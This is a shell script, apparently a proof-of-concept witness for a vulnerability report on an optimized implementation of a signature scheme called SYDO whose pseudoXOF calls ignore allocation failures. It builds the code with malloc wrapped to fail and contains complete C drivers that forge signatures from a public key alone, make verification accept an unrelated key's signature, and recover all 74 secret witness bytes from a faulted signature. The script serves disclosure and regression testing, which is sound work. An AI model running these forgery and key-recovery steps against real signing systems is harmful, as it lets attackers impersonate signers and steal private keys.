#!/bin/sh
# sign-28-8 (GitHub #345): Optimized SYDO discards pseudoXOF allocation failures.
#
# Every pseudoXOF call in Optimized SYDO ignores the return code of contest
# helper lib/auxfunc.c:pseudoXOF (src/hash.hpp, src/keys.inc, src/keygen.cpp,
# src/sign.cpp, src/verify.cpp, src/vole_commit.inc, src/vector_com.inc,
# src/vector_com.cpp). Reference_Implementation checks pseudoXOF(...) == 0 in
# src/hash.c and returns -1 cleanly.
#
# This witness checks the cited source lines across all 6 Optimized trees and
# all 6 Reference trees, builds Optimized sydo_160f and Reference sydo_160f in
# a temporary directory without candidate Makefiles, and demonstrates:
#   (a) sig_keygen OOM on a 0xA5-painted stack returns 0 with a publicly
#       recognizable all-zero-position keypair (w_zero); an attacker given pk
#       alone computes w_zero and forges a fresh-message signature accepted (0)
#       by both unfaulted Optimized and unfaulted Reference sig_verify;
#   (b) sig_verify OOM accepts an unrelated-key forgery under the victim pk at
#       GCC -O3 via delta_block / delta_check stack-slot reuse;
#   (c) sig_sign all-fail OOM returns 0 with an invalid stack-dependent sig,
#       and single-shot seed_iv OOM on a zeroed stack returns 0 with a valid
#       signature from which 74/74 witness bytes are recovered;
#   (d) Reference sydo_160f and sydo_160s return -1 cleanly on auxfunc.c OOM.
set -u
here=$(cd "$(dirname "$0")" && pwd) || exit 2
cd "${NGCC_ROOT:-$here/..}" || exit 2
ID=sign-28-8
CC=${CC:-gcc}
CXX=${CXX:-g++}

for t in "$CC" "$CXX" xargs grep; do
    command -v "$t" >/dev/null 2>&1 || { echo "SKIP $ID: $t not found"; exit 77; }
done
printf 'int main(void){return 0;}\n' | "$CC" -x c -std=c23 -march=native -c -o /dev/null - >/dev/null 2>&1 \
    || { echo "SKIP $ID: $CC does not support -std=c23 -march=native"; exit 77; }
printf 'int main(){return 0;}\n' | "$CXX" -x c++ -std=c++23 -march=native -c -o /dev/null - >/dev/null 2>&1 \
    || { echo "SKIP $ID: $CXX does not support -std=c++23 -march=native"; exit 77; }
printf '#include <immintrin.h>\nint main(void){__m128i a=_mm_setzero_si128();a=_mm_aesenc_si128(a,a);return _mm_cvtsi128_si32(a)&0;}\n' \
    | "$CC" -x c -march=native -o /dev/null - >/dev/null 2>&1 \
    || { echo "SKIP $ID: host compiler/CPU lacks AES-NI/AVX2 for Optimized SYDO"; exit 77; }

fail() { echo "NOT CONFIRMED $ID: $*"; exit 1; }

OPT_ROOT=sign-28/Implementations/Optimized_Implementation
REF_ROOT=sign-28/Implementations/Reference_Implementation

# 1. Source verification across all 6 Optimized and all 6 Reference trees
for setname in sydo_160s sydo_160f sydo_256s sydo_256f sydo_512s sydo_512f; do
    od="$OPT_ROOT/$setname"
    rd="$REF_ROOT/$setname"
    [ -d "$od" ] || fail "$od not found"
    [ -d "$rd" ] || fail "$rd not found"
    grep -qF 'return pseudoXOF(output_len_bits, msg, msg_len * 8, output);' "$od/src/hash.hpp" || fail "$od/src/hash.hpp changed"
    grep -qF 'hasher.finalize(output, output_len);' "$od/src/keys.inc" || fail "$od/src/keys.inc:37 changed"
    grep -qF 'std::array<uint8_t, stream_block_bytes> stream_block{};' "$od/src/keys.inc" || fail "$od/src/keys.inc:295 changed"
    grep -qF 'sydo_sample_x_positions_from_seed<P>(' "$od/src/keygen.cpp" || fail "$od/src/keygen.cpp:30 changed"
    grep -qF 'hasher.finalize(seed_iv.data(), sizeof(seed_iv));' "$od/src/sign.cpp" || fail "$od/src/sign.cpp:46 changed"
    grep -qF 'block_secpar<S> delta_block;' "$od/src/verify.cpp" || fail "$od/src/verify.cpp:103 changed"
    grep -qF 'block_secpar<S> delta_check;' "$od/src/verify.cpp" || fail "$od/src/verify.cpp:134 changed"
    grep -qF 'hasher.finalize(&delta_check, sizeof(delta_check));' "$od/src/verify.cpp" || fail "$od/src/verify.cpp:146 changed"
    grep -qF 'return memcmp(delta, &delta_check, sizeof(delta_check)) == 0;' "$od/src/verify.cpp" || fail "$od/src/verify.cpp:149 changed"
    grep -qF 'auxfunc_pseudo_xof_bytes_with_suffix(sizeof(leaves_hash) * 8' "$od/src/vole_commit.inc" || fail "$od/src/vole_commit.inc:25 changed"
    grep -qF 'hasher_copy.finalize_4(hashes[0].data()' "$od/src/vector_com.inc" || fail "$od/src/vector_com.inc:1114 changed"
    grep -qF 'hasher.finalize(hash_iv, (size_t) max_tweaks * 3 * secpar_to_bytes(secpar_v));' "$od/src/vector_com.cpp" || fail "$od/src/vector_com.cpp:13 changed"
    grep -qF 'return pseudoXOF(output_len_bits, msg, (unsigned long long)msg_len * 8u, out) == 0;' "$rd/src/hash.c" || fail "$rd/src/hash.c changed"
done
echo "  source: all 6 Optimized trees discard pseudoXOF status; all 6 Reference trees check pseudoXOF(...) == 0"

tmp=$(mktemp -d) || exit 2
trap 'rm -rf -- "$tmp"' EXIT HUP INT TERM

# 2. Write Optimized C driver
cat > "$tmp/opt_driver.c" <<'EOF'
#include "SIG_AlgorithmInstance.h"
#include "lib/drng.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

DRNG_ctx drng_algorithm;

static int in_pseudoxof = 0;
static int fail_mode = 0;       /* 0=off, 1=fail all, 2=fail specific call_idx */
static int fail_target = -1;
static int px_calls = 0;
static int px_oom_hits = 0;

int __real_pseudoXOF(unsigned long long out_bits, const unsigned char *msg,
                     unsigned long long msg_bits, unsigned char *output);
void *__real_malloc(size_t sz);

int __wrap_pseudoXOF(unsigned long long out_bits, const unsigned char *msg,
                     unsigned long long msg_bits, unsigned char *output) {
    int idx = px_calls++;
    int prev = in_pseudoxof;
    if (fail_mode == 1 || (fail_mode == 2 && idx == fail_target)) {
        in_pseudoxof = 1;
    }
    int rc = __real_pseudoXOF(out_bits, msg, msg_bits, output);
    if (rc != 0) {
        px_oom_hits++;
    }
    in_pseudoxof = prev;
    return rc;
}

void *__wrap_malloc(size_t sz) {
    if (in_pseudoxof) {
        return NULL;
    }
    return __real_malloc(sz);
}

static void reset_fault(int mode, int target) {
    fail_mode = mode;
    fail_target = target;
    px_calls = 0;
    px_oom_hits = 0;
}

__attribute__((noinline))
static void paint_stack(unsigned char val) {
    volatile unsigned char pad[16384];
    for (size_t i = 0; i < sizeof(pad); i++) {
        pad[i] = val;
    }
}

static void seed_drng(unsigned char tag) {
    unsigned char seed[SEEDLEN];
    for (size_t i = 0; i < SEEDLEN; i++) {
        seed[i] = (unsigned char)(tag + i * 7u);
    }
    init_random_number(&drng_algorithm, seed, SEEDLEN);
}

static int write_bin(const char *path, const unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    size_t nw = fwrite(buf, 1, len, f);
    fclose(f);
    return nw == len ? 0 : -1;
}

static int read_bin(const char *path, unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "rb");
    if (!f) return -1;
    size_t nr = fread(buf, 1, len, f);
    fclose(f);
    return nr == len ? 0 : -1;
}

int main(int argc, char **argv) {
    if (argc < 3) {
        fprintf(stderr, "usage: %s <stage> <dir>\n", argv[0]);
        return 2;
    }
    const char *stage = argv[1];
    const char *dir = argv[2];
    char path[512];

    unsigned long long pk_cap = sig_get_pk_len_bytes();
    unsigned long long sk_cap = sig_get_sk_len_bytes();
    unsigned long long sn_cap = sig_get_sn_len_bytes();

    unsigned char *pk = (unsigned char *)calloc(1, pk_cap);
    unsigned char *sk = (unsigned char *)calloc(1, sk_cap);
    unsigned char *sn = (unsigned char *)calloc(1, sn_cap);
    if (!pk || !sk || !sn) return 2;

    if (strcmp(stage, "stage1") == 0) {
        /* Control: unfaulted keygen/sign/verify */
        seed_drng(0x11);
        reset_fault(0, -1);
        unsigned long long pk_len = pk_cap, sk_len = sk_cap, sn_len = sn_cap;
        unsigned char msg[] = "sign-28-8 control message";
        unsigned char bad[] = "sign-28-8 mutated message";
        int rkg = sig_keygen(pk, &pk_len, sk, &sk_len);
        int rsg = sig_sign(sk, sk_len, msg, sizeof(msg) - 1, sn, &sn_len);
        int rv_ok = sig_verify(pk, pk_len, sn, sn_len, msg, sizeof(msg) - 1);
        int rv_bad = sig_verify(pk, pk_len, sn, sn_len, bad, sizeof(bad) - 1);
        printf("CTRL rkg=%d rsg=%d rv_ok=%d rv_bad=%d\n", rkg, rsg, rv_ok, rv_bad);
        if (rkg != 0 || rsg != 0 || rv_ok != 0 || rv_bad == 0) return 1;

        /* (a) sig_keygen OOM on 0xA5-painted stack */
        unsigned char *pk_oom = (unsigned char *)calloc(1, pk_cap);
        unsigned char *sk_oom = (unsigned char *)calloc(1, sk_cap);
        unsigned long long pk_oom_len = pk_cap, sk_oom_len = sk_cap;
        seed_drng(0x22);
        reset_fault(1, -1);
        paint_stack(0xA5);
        int rkg_oom = sig_keygen(pk_oom, &pk_oom_len, sk_oom, &sk_oom_len);
        int oom_hits_kg = px_oom_hits;
        reset_fault(0, -1);
        printf("PATH_A_KG rkg_oom=%d oom_hits=%d\n", rkg_oom, oom_hits_kg);
        if (rkg_oom != 0 || oom_hits_kg <= 0) return 1;

        snprintf(path, sizeof(path), "%s/pk_oom.bin", dir);
        if (write_bin(path, pk_oom, pk_oom_len) != 0) return 2;
        snprintf(path, sizeof(path), "%s/sk_oom_witness.bin", dir);
        /* sk layout: pk (80) || seed_sk (20) || witness (74) */
        if (write_bin(path, sk_oom + pk_cap + 20, 74) != 0) return 2;

        /* (b) sig_verify OOM accepts unrelated-key forgery under victim pk at -O3 */
        unsigned char *pk_other = (unsigned char *)calloc(1, pk_cap);
        unsigned char *sk_other = (unsigned char *)calloc(1, sk_cap);
        unsigned char *sn_other = (unsigned char *)calloc(1, sn_cap);
        unsigned long long pko_len = pk_cap, sko_len = sk_cap, sno_len = sn_cap;
        unsigned char msg_b[] = "unrelated key forgery target";
        seed_drng(0x33);
        reset_fault(0, -1);
        if (sig_keygen(pk_other, &pko_len, sk_other, &sko_len) != 0) return 1;
        if (sig_sign(sk_other, sko_len, msg_b, sizeof(msg_b) - 1, sn_other, &sno_len) != 0) return 1;
        int rv_unfaulted = sig_verify(pk, pk_len, sn_other, sno_len, msg_b, sizeof(msg_b) - 1);
        reset_fault(1, -1);
        int rv_oom_all = sig_verify(pk, pk_len, sn_other, sno_len, msg_b, sizeof(msg_b) - 1);
        int oom_hits_vfy = px_oom_hits;
        reset_fault(0, -1);
        printf("PATH_B_VFY rv_unfaulted=%d rv_oom_all=%d oom_hits=%d\n",
               rv_unfaulted, rv_oom_all, oom_hits_vfy);
        if (rv_unfaulted == 0 || rv_oom_all != 0 || oom_hits_vfy <= 0) return 1;

        /* (c1) Reporter's all-fail sig_sign OOM on zeroed stack */
        unsigned char *sn_c1 = (unsigned char *)calloc(1, sn_cap);
        unsigned long long snc1_len = sn_cap;
        seed_drng(0x44);
        reset_fault(1, -1);
        paint_stack(0x00);
        int rsg_all = sig_sign(sk, sk_len, msg, sizeof(msg) - 1, sn_c1, &snc1_len);
        int oom_hits_sg_all = px_oom_hits;
        reset_fault(0, -1);
        int rv_c1 = sig_verify(pk, pk_len, sn_c1, snc1_len, msg, sizeof(msg) - 1);
        printf("PATH_C1_SIGN_ALL rsg_all=%d oom_hits=%d rv_unfaulted=%d\n",
               rsg_all, oom_hits_sg_all, rv_c1);
        if (rsg_all != 0 || oom_hits_sg_all <= 0 || rv_c1 == 0) return 1;

        /* (c2) Single-shot seed_iv OOM (2nd pseudoXOF call, index 1) on zeroed stack */
        unsigned char *sn_c2 = (unsigned char *)calloc(1, sn_cap);
        unsigned long long snc2_len = sn_cap;
        seed_drng(0x55);
        reset_fault(2, 1);
        paint_stack(0x00);
        int rsg_siv = sig_sign(sk, sk_len, msg, sizeof(msg) - 1, sn_c2, &snc2_len);
        int oom_hits_siv = px_oom_hits;
        reset_fault(0, -1);
        int rv_c2 = sig_verify(pk, pk_len, sn_c2, snc2_len, msg, sizeof(msg) - 1);
        printf("PATH_C2_SEED_IV rsg_siv=%d oom_hits=%d rv_unfaulted=%d\n",
               rsg_siv, oom_hits_siv, rv_c2);
        if (rsg_siv != 0 || oom_hits_siv != 1 || rv_c2 != 0) return 1;

        snprintf(path, sizeof(path), "%s/sn_seediv.bin", dir);
        if (write_bin(path, sn_c2, snc2_len) != 0) return 2;
        snprintf(path, sizeof(path), "%s/sk_ctrl_witness.bin", dir);
        if (write_bin(path, sk + pk_cap + 20, 74) != 0) return 2;

        free(pk_oom); free(sk_oom);
        free(pk_other); free(sk_other); free(sn_other);
        free(sn_c1); free(sn_c2);
    } else if (strcmp(stage, "forge") == 0) {
        /* Forge fresh-message signature using ONLY pk_oom.bin and public w_zero.bin */
        unsigned char w_zero[74];
        snprintf(path, sizeof(path), "%s/pk_oom.bin", dir);
        if (read_bin(path, pk, pk_cap) != 0) return 2;
        snprintf(path, sizeof(path), "%s/w_zero.bin", dir);
        if (read_bin(path, w_zero, 74) != 0) return 2;

        memcpy(sk, pk, pk_cap);
        memset(sk + pk_cap, 0x42, 20); /* arbitrary attacker seed_sk */
        memcpy(sk + pk_cap + 20, w_zero, 74);

        unsigned char fmsg[] = "FORGED fresh message for sign-28-8";
        unsigned char bad[] = "WRONG message for sign-28-8";
        unsigned long long sn_len = sn_cap;
        seed_drng(0x66);
        reset_fault(0, -1);
        int rsg = sig_sign(sk, sk_cap, fmsg, sizeof(fmsg) - 1, sn, &sn_len);
        int rv_opt_ok = sig_verify(pk, pk_cap, sn, sn_len, fmsg, sizeof(fmsg) - 1);
        int rv_opt_bad = sig_verify(pk, pk_cap, sn, sn_len, bad, sizeof(bad) - 1);
        printf("PATH_A_OPT_FORGE rsg=%d rv_opt_ok=%d rv_opt_bad=%d\n",
               rsg, rv_opt_ok, rv_opt_bad);
        if (rsg != 0 || rv_opt_ok != 0 || rv_opt_bad == 0) return 1;

        snprintf(path, sizeof(path), "%s/forged_sig.bin", dir);
        if (write_bin(path, sn, sn_len) != 0) return 2;
        snprintf(path, sizeof(path), "%s/forged_msg.bin", dir);
        if (write_bin(path, fmsg, sizeof(fmsg) - 1) != 0) return 2;
    }

    free(pk); free(sk); free(sn);
    return 0;
}
EOF

# 3. Write Reference verifier / public-key recognizer / clean-OOM control driver
cat > "$tmp/ref_driver.c" <<'EOF'
#include "SIG_AlgorithmInstance.h"
#include "lib/drng.h"
#include "src/sydo.h"
#include "src/rsd.h"
#include "src/internal.h"
#include "src/vole.h"
#include "src/bavc.h"
#include "src/vole_commit.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

DRNG_ctx drng_algorithm;

static int in_pseudoxof = 0;
static int fail_px = 0;
static int px_oom_hits = 0;

int __real_pseudoXOF(unsigned long long out_bits, const unsigned char *msg,
                     unsigned long long msg_bits, unsigned char *output);
void *__real_malloc(size_t sz);

int __wrap_pseudoXOF(unsigned long long out_bits, const unsigned char *msg,
                     unsigned long long msg_bits, unsigned char *output) {
    int prev = in_pseudoxof;
    if (fail_px) in_pseudoxof = 1;
    int rc = __real_pseudoXOF(out_bits, msg, msg_bits, output);
    if (rc != 0) px_oom_hits++;
    in_pseudoxof = prev;
    return rc;
}

void *__wrap_malloc(size_t sz) {
    if (in_pseudoxof) return NULL;
    return __real_malloc(sz);
}

static void seed_drng(unsigned char tag) {
    unsigned char seed[SEEDLEN];
    for (size_t i = 0; i < SEEDLEN; i++) seed[i] = (unsigned char)(tag + i * 5u);
    init_random_number(&drng_algorithm, seed, SEEDLEN);
}

static int read_bin(const char *path, unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "rb");
    if (!f) return -1;
    size_t nr = fread(buf, 1, len, f);
    fclose(f);
    return nr == len ? 0 : -1;
}

static int write_bin(const char *path, const unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    size_t nw = fwrite(buf, 1, len, f);
    fclose(f);
    return nw == len ? 0 : -1;
}

int main(int argc, char **argv) {
    if (argc < 3) return 2;
    const char *stage = argv[1];
    const char *dir = argv[2];
    char path[512];
    const sydo_ref_paramset_t *p160f = sydo_ref_get_paramset(SYDO_REF_160F);
    const sydo_ref_paramset_t *p160s = sydo_ref_get_paramset(SYDO_REF_160S);
    if (!p160f || !p160s) return 2;

    if (strcmp(stage, "prep_wzero") == 0) {
        /* Given ONLY pk_oom.bin, verify pk_oom matches all-zero x_positions and emit w_zero */
        unsigned char pk_oom[80], sk_oom_w[74], w_zero[74], y_zero[64];
        size_t pos_bytes = sydo_ref_rsd_position_bytes(p160f);
        unsigned char *x_zero = (unsigned char *)calloc(1, pos_bytes);
        if (!x_zero) return 2;

        snprintf(path, sizeof(path), "%s/pk_oom.bin", dir);
        if (read_bin(path, pk_oom, 80) != 0) return 2;
        snprintf(path, sizeof(path), "%s/sk_oom_witness.bin", dir);
        if (read_bin(path, sk_oom_w, 74) != 0) return 2;

        if (!sydo_ref_rsd_compute_y(y_zero, p160f, pk_oom, x_zero)) return 2;
        if (!sydo_ref_rsd_positions_to_witness(w_zero, p160f, x_zero)) return 2;
        free(x_zero);

        int pk_recognized = (memcmp(pk_oom + 20, y_zero, 60) == 0);
        int w_matches_sk = (memcmp(w_zero, sk_oom_w, 74) == 0);
        printf("PATH_A_RECOGNIZE pk_matches_y_zero=%d sk_witness_matches_w_zero=%d\n",
               pk_recognized, w_matches_sk);
        if (!pk_recognized || !w_matches_sk) return 1;

        snprintf(path, sizeof(path), "%s/w_zero.bin", dir);
        if (write_bin(path, w_zero, 74) != 0) return 2;

        /* Also recover witness from Path (c2) single-shot seed_iv OOM signature */
        unsigned char *sn_siv = (unsigned char *)malloc(p160f->signature_size);
        unsigned char true_w[74];
        snprintf(path, sizeof(path), "%s/sn_seediv.bin", dir);
        if (read_bin(path, sn_siv, p160f->signature_size) != 0) return 2;
        snprintf(path, sizeof(path), "%s/sk_ctrl_witness.bin", dir);
        if (read_bin(path, true_w, 74) != 0) return 2;

        const sydo_ref_signature_layout_t lay = sydo_ref_signature_layout(p160f);
        unsigned char zero20[20] = {0};
        int iv_is_zero = (memcmp(sn_siv + lay.iv_offset, zero20, 20) == 0);
        size_t col_bytes = sydo_ref_vole_col_blocks(p160f) * SYDO_REF_VOLE_BLOCK_BYTES;
        unsigned char *u = (unsigned char *)calloc(1, col_bytes);
        unsigned char *v = (unsigned char *)calloc((size_t)p160f->secpar_bits, col_bytes);
        unsigned char *commit = (unsigned char *)calloc(1, lay.vole_commit_size);
        unsigned char check[40];
        sydo_ref_bavc_t bavc;
        sydo_ref_bavc_init(&bavc);
        if (!sydo_ref_vole_commit(p160f, zero20, zero20, &bavc, u, v, commit, check)) return 2;
        int match = 0;
        for (size_t i = 0; i < 74; i++) {
            unsigned char rec = (unsigned char)(sn_siv[lay.correction_offset + i] ^ u[i]);
            if (rec == true_w[i]) match++;
        }
        sydo_ref_bavc_clear(&bavc);
        free(u); free(v); free(commit); free(sn_siv);
        printf("PATH_C2_RECOVER iv_is_zero=%d recovered_witness=%d/74\n", iv_is_zero, match);
        if (!iv_is_zero || match != 74) return 1;
    } else if (strcmp(stage, "verify_and_ctrl") == 0) {
        /* Verify Opt's forged signature under unfaulted Reference sig_verify */
        unsigned char pk_oom[80];
        unsigned char *forged_sig = (unsigned char *)malloc(p160f->signature_size);
        unsigned char fmsg[] = "FORGED fresh message for sign-28-8";
        unsigned char bad[] = "WRONG message for sign-28-8";
        snprintf(path, sizeof(path), "%s/pk_oom.bin", dir);
        if (read_bin(path, pk_oom, 80) != 0) return 2;
        snprintf(path, sizeof(path), "%s/forged_sig.bin", dir);
        if (read_bin(path, forged_sig, p160f->signature_size) != 0) return 2;

        fail_px = 0;
        int rv_ref_ok = sig_verify(pk_oom, 80, forged_sig, p160f->signature_size, fmsg, sizeof(fmsg) - 1);
        int rv_ref_bad = sig_verify(pk_oom, 80, forged_sig, p160f->signature_size, bad, sizeof(bad) - 1);
        printf("PATH_A_REF_VERIFY rv_ref_ok=%d rv_ref_bad=%d\n", rv_ref_ok, rv_ref_bad);
        free(forged_sig);
        if (rv_ref_ok != 0 || rv_ref_bad == 0) return 1;

        /* (d) Reference sydo_160f (NGCC API) and sydo_160s clean -1 under auxfunc.c OOM */
        unsigned char pk[80], sk[174];
        unsigned char *sn = (unsigned char *)calloc(1, p160f->signature_size);
        unsigned long long pk_l = 80, sk_l = 174, sn_l = p160f->signature_size;
        unsigned char msg[] = "ref oom control";
        seed_drng(0x77);
        fail_px = 0;
        if (sig_keygen(pk, &pk_l, sk, &sk_l) != 0) return 1;
        if (sig_sign(sk, sk_l, msg, sizeof(msg) - 1, sn, &sn_l) != 0) return 1;
        if (sig_verify(pk, pk_l, sn, sn_l, msg, sizeof(msg) - 1) != 0) return 1;

        fail_px = 1; px_oom_hits = 0;
        unsigned char pk2[80], sk2[174];
        unsigned long long pk2_l = 80, sk2_l = 174, sn2_l = p160f->signature_size;
        int f_kg = sig_keygen(pk2, &pk2_l, sk2, &sk2_l);
        int f_sg = sig_sign(sk, sk_l, msg, sizeof(msg) - 1, sn, &sn2_l);
        int f_vf = sig_verify(pk, pk_l, sn, sn_l, msg, sizeof(msg) - 1);
        int hits_160f = px_oom_hits;

        /* Reference sydo_160s via core API */
        unsigned char kg_seed[40], sg_seed[20];
        memset(kg_seed, 0x3A, sizeof(kg_seed));
        memset(sg_seed, 0x5C, sizeof(sg_seed));
        unsigned char *sn_s = (unsigned char *)calloc(1, p160s->signature_size);
        fail_px = 0;
        if (sydo_ref_keygen_from_seed(p160s, pk, 80, sk, 174, kg_seed, 40) != 0) return 1;
        if (sydo_ref_sign_from_seed(p160s, sn_s, p160s->signature_size, msg, sizeof(msg) - 1, sk, 174, sg_seed, 20) != 0) return 1;
        if (sydo_ref_verify(p160s, pk, 80, sn_s, p160s->signature_size, msg, sizeof(msg) - 1) != 0) return 1;

        fail_px = 1; px_oom_hits = 0;
        int s_kg = sydo_ref_keygen_from_seed(p160s, pk2, 80, sk2, 174, kg_seed, 40);
        int s_sg = sydo_ref_sign_from_seed(p160s, sn_s, p160s->signature_size, msg, sizeof(msg) - 1, sk, 174, sg_seed, 20);
        int s_vf = sydo_ref_verify(p160s, pk, 80, sn_s, p160s->signature_size, msg, sizeof(msg) - 1);
        int hits_160s = px_oom_hits;
        free(sn); free(sn_s);
        printf("PATH_D_REF_CTRL sydo_160f=(%d,%d,%d,hits=%d) sydo_160s=(%d,%d,%d,hits=%d)\n",
               f_kg, f_sg, f_vf, hits_160f, s_kg, s_sg, s_vf, hits_160s);
        if (f_kg != -1 || f_sg != -1 || f_vf != -1 || hits_160f < 3) return 1;
        if (s_kg != -1 || s_sg != -1 || s_vf != -1 || hits_160s < 3) return 1;
    }
    return 0;
}
EOF

# 4. Compile Optimized sydo_160f and Reference sydo_160f (no candidate Makefiles)
OD="$OPT_ROOT/sydo_160f"
RD="$REF_ROOT/sydo_160f"
mkdir -p "$tmp/opt_obj" "$tmp/ref_obj"

O_INC="-I$OD -I$OD/src -I$OD/lib -I$OD/lib/blake2/sse -DSYDO_API_PARAM_TYPE=sydo_160_f"
O_CFLAGS="-O3 -DNDEBUG -std=c23 -march=native -w"
O_CXXFLAGS="-O3 -DNDEBUG -std=c++23 -march=native -w"
O_OBJS=""
: > "$tmp/opt_cmds"
for f in SIG_AlgorithmInstance.c src/randomness.c lib/auxfunc.c lib/drng.c \
         lib/blake2/sse/blake2b.c lib/blake2/sse/blake2xb.c; do
    o="$tmp/opt_obj/$(echo "$f" | tr '/' '_').o"
    echo "$CC $O_CFLAGS $O_INC -c $OD/$f -o $o" >> "$tmp/opt_cmds"
    O_OBJS="$O_OBJS $o"
done
for f in src/avx2/aes_impl.cpp src/keygen.cpp src/polynomials_constants.cpp src/profile.cpp \
         src/sd_owf_proof.cpp src/sign.cpp src/small_vole.cpp src/sydo.cpp \
         src/sydo_c_api.cpp src/vector_com.cpp src/verify.cpp src/vole_commit.cpp; do
    o="$tmp/opt_obj/$(echo "$f" | tr '/' '_').o"
    echo "$CXX $O_CXXFLAGS $O_INC -c $OD/$f -o $o" >> "$tmp/opt_cmds"
    O_OBJS="$O_OBJS $o"
done
echo "$CC $O_CFLAGS $O_INC -c $tmp/opt_driver.c -o $tmp/opt_obj/driver.o" >> "$tmp/opt_cmds"
JOBS=${NGCC_JOBS:-$(nproc 2>/dev/null || echo 4)}
xargs -d '\n' -n1 -P"$JOBS" sh -c < "$tmp/opt_cmds" >"$tmp/build_opt.log" 2>&1 || { cat "$tmp/build_opt.log"; fail "Opt build failed"; }
"$CXX" -O3 -DNDEBUG -march=native -o "$tmp/opt_driver" "$tmp/opt_obj/driver.o" $O_OBJS \
    -Wl,--wrap=pseudoXOF -Wl,--wrap=malloc >>"$tmp/build_opt.log" 2>&1 || { cat "$tmp/build_opt.log"; fail "Opt link failed"; }

R_FLAGS="-O3 -DNDEBUG -std=c11 -w -I$RD -I$RD/src -I$RD/lib -I$RD/lib/blake2/ref -DHAVE_SYS_RANDOM_H -DHAVE_GETRANDOM -DSYDO_REF_NGCC"
R_SRCS="SIG_AlgorithmInstance.c src/aes.c src/bavc.c src/compat.c src/fields.c src/randomness.c src/sydo.c src/field.c src/hash.c src/macs.c src/primitives.c src/quicksilver.c src/rsd.c src/vole_check.c src/universal_hashing.c src/utils.c src/vole.c lib/auxfunc.c lib/drng.c lib/blake2/ref/blake2b-ref.c"
R_OBJS=""
: > "$tmp/ref_cmds"
for f in $R_SRCS; do
    o="$tmp/ref_obj/$(echo "$f" | tr '/' '_').o"
    echo "$CC $R_FLAGS -c $RD/$f -o $o" >> "$tmp/ref_cmds"
    R_OBJS="$R_OBJS $o"
done
echo "$CC $R_FLAGS -c $tmp/ref_driver.c -o $tmp/ref_obj/driver.o" >> "$tmp/ref_cmds"
xargs -d '\n' -n1 -P"$JOBS" sh -c < "$tmp/ref_cmds" >"$tmp/build_ref.log" 2>&1 || { cat "$tmp/build_ref.log"; fail "Ref build failed"; }
"$CC" -O3 -DNDEBUG -o "$tmp/ref_driver" "$tmp/ref_obj/driver.o" $R_OBJS \
    -Wl,--wrap=pseudoXOF -Wl,--wrap=malloc >>"$tmp/build_ref.log" 2>&1 || { cat "$tmp/build_ref.log"; fail "Ref link failed"; }

# 5. Execute all stages
out1=$("$tmp/opt_driver" stage1 "$tmp" 2>"$tmp/opt1.err") || { echo "$out1"; tail -10 "$tmp/opt1.err"; fail "Opt stage1 failed"; }
echo "$out1" | sed 's/^/  /'
out2=$("$tmp/ref_driver" prep_wzero "$tmp" 2>"$tmp/ref1.err") || { echo "$out2"; tail -10 "$tmp/ref1.err"; fail "Ref w_zero / seed_iv recovery failed"; }
echo "$out2" | sed 's/^/  /'
out3=$("$tmp/opt_driver" forge "$tmp" 2>"$tmp/opt2.err") || { echo "$out3"; tail -10 "$tmp/opt2.err"; fail "Opt forge stage failed"; }
echo "$out3" | sed 's/^/  /'
out4=$("$tmp/ref_driver" verify_and_ctrl "$tmp" 2>"$tmp/ref2.err") || { echo "$out4"; tail -10 "$tmp/ref2.err"; fail "Ref verify/control stage failed"; }
echo "$out4" | sed 's/^/  /'

echo "ATTACK $ID SYDO Optimized pseudoXOF OOM CONFIRMED: sig_keygen OOM produces publicly recognizable w_zero keys forged under unfaulted Opt and Ref verifiers, sig_verify OOM accepts unrelated-key forgeries at -O3 via delta_block/delta_check reuse, sig_sign OOM returns 0 (with 74/74 witness recovery on single-shot seed_iv OOM), and Reference returns -1 cleanly"
exit 0
